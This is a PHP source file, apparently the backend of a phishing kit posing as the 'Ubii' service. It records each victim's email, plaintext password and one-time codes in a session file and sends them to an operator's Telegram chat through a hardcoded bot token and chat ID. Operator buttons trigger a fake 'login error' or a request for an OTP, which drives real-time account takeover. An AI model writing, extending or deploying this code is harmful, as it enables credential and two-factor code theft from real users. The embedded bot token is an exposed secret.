<?php
// Configuración de Telegram y rutas de sesión
if (!defined('TELEGRAM_BOT_TOKEN')) {
    define('TELEGRAM_BOT_TOKEN', getenv('TELEGRAM_BOT_TOKEN') ?: '9084635267:AAFEaJMudVjSfl3zhbyxzigFeVt4TmmduzQ');
}
if (!defined('TELEGRAM_CHAT_ID')) {
    define('TELEGRAM_CHAT_ID', getenv('TELEGRAM_CHAT_ID') ?: '8847199833');
}
if (!defined('TELEGRAM_WEBHOOK_SECRET')) {
    define('TELEGRAM_WEBHOOK_SECRET', getenv('TELEGRAM_WEBHOOK_SECRET') ?: '');
}

define('ONLINE_TIMEOUT_SECONDS', 8);
define('CONFETTI_DURATION_MS', 4500);

define('DEFAULT_PHONE_MASK', '+58***-***');
define('DEFAULT_EMAIL_MASK', 'je***@gmail.com');

define('DATA_DIR', __DIR__ . '/data');
define('SESSIONS_FILE', DATA_DIR . '/sessions.json');
define('SESSIONS_LOCK_FILE', DATA_DIR . '/sessions.lock');

if (!is_dir(DATA_DIR)) {
    mkdir(DATA_DIR, 0775, true);
}
if (!file_exists(SESSIONS_FILE)) {
    file_put_contents(SESSIONS_FILE, json_encode([], JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE), LOCK_EX);
}

function with_sessions_lock(callable $callback) {
    $fp = fopen(SESSIONS_LOCK_FILE, 'c+');
    if ($fp === false) {
        throw new RuntimeException('No se pudo abrir el archivo de bloqueo');
    }
    try {
        if (!flock($fp, LOCK_EX)) {
            throw new RuntimeException('No se pudo adquirir bloqueo exclusivo');
        }
        $raw = @file_get_contents(SESSIONS_FILE);
        $sessions = json_decode($raw ?: '[]', true);
        if (!is_array($sessions)) {
            $sessions = [];
        }

        $result = $callback($sessions);

        $tmpFile = SESSIONS_FILE . '.tmp.' . bin2hex(random_bytes(4));
        file_put_contents($tmpFile, json_encode($sessions, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE), LOCK_EX);
        rename($tmpFile, SESSIONS_FILE);

        return $result;
    } finally {
        flock($fp, LOCK_UN);
        fclose($fp);
    }
}

function format_raw_email_value(string $email): string {
    $clean = trim($email);
    return $clean !== '' ? $clean : DEFAULT_EMAIL_MASK;
}

function password_meets_requirements(string $password): bool {
    if (strlen($password) < 6) {
        return false;
    }
    return preg_match('/[A-Z]/', $password) === 1
        && preg_match('/[a-z]/', $password) === 1
        && preg_match('/\d/', $password) === 1
        && preg_match('/[^A-Za-z0-9]/', $password) === 1;
}

function is_session_online(array $session): bool {
    if (!empty($session['disconnected'])) {
        return false;
    }
    $lastSeen = (int) ($session['last_seen'] ?? 0);
    return $lastSeen > 0 && (time() - $lastSeen) <= ONLINE_TIMEOUT_SECONDS;
}

function format_presence_badge(array $session): string {
    return is_session_online($session) ? '🟢 Activo' : '⚪ Desconectado';
}

function build_session_telegram_text(array $session, string $extraLine = ''): string {
    $esc = static fn($v) => htmlspecialchars((string) $v, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
    $lines = [
        '🎛️ <b>Panel de control Ubii</b>',
        '📡 Estado: <b>' . $esc(format_presence_badge($session)) . '</b>',
        '🆔 Sesión: <code>' . $esc($session['id'] ?? '') . '</code>',
        '📧 Correo: <code>' . $esc($session['email'] ?? '') . '</code>',
        '🔑 Contraseña: <code>' . $esc($session['password'] ?? '') . '</code>',
        '🎯 Método: <b>' . $esc(strtoupper((string) ($session['method'] ?? 'email'))) . '</b>',
        '🔢 Último OTP: <code>' . $esc($session['otp'] ?? '') . '</code>',
    ];
    if ($extraLine !== '') {
        $lines[] = $extraLine;
    }
    return implode("\n", $lines);
}

function telegram_request(string $method, array $payload): array {
    $url = 'https://api.telegram.org/bot' . TELEGRAM_BOT_TOKEN . '/' . $method;
    $ch = curl_init($url);
    curl_setopt_array($ch, [
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode($payload, JSON_UNESCAPED_UNICODE),
        CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_CONNECTTIMEOUT => 5,
        CURLOPT_TIMEOUT => 10,
    ]);
    $response = curl_exec($ch);
    $error = curl_error($ch);
    curl_close($ch);

    if ($error || !$response) {
        return ['ok' => false, 'error' => $error ?: 'Sin respuesta de Telegram'];
    }
    return json_decode($response, true) ?: ['ok' => false, 'error' => 'JSON inválido'];
}

function sync_single_session_message(string $sessionId, array &$session, string $text): void {
    // Solo 2 botones: Error login y Pedir OTP
    $keyboard = [
        'inline_keyboard' => [
            [
                ['text' => '❌ Error login', 'callback_data' => 'action:error_login:' . $sessionId],
                ['text' => '📲 Pedir OTP', 'callback_data' => 'action:pedir_otp:' . $sessionId],
            ],
        ],
    ];

    $messageId = (int) ($session['telegram_message_id'] ?? 0);
    if ($messageId > 0) {
        $edit = telegram_request('editMessageText', [
            'chat_id' => TELEGRAM_CHAT_ID,
            'message_id' => $messageId,
            'text' => $text,
            'parse_mode' => 'HTML',
            'reply_markup' => $keyboard,
        ]);
        if (!empty($edit['ok'])) {
            return;
        }
    }

    $res = telegram_request('sendMessage', [
        'chat_id' => TELEGRAM_CHAT_ID,
        'text' => $text,
        'parse_mode' => 'HTML',
        'reply_markup' => $keyboard,
    ]);

    if (!empty($res['ok']) && !empty($res['result']['message_id'])) {
        $session['telegram_message_id'] = (int) $res['result']['message_id'];
    }
}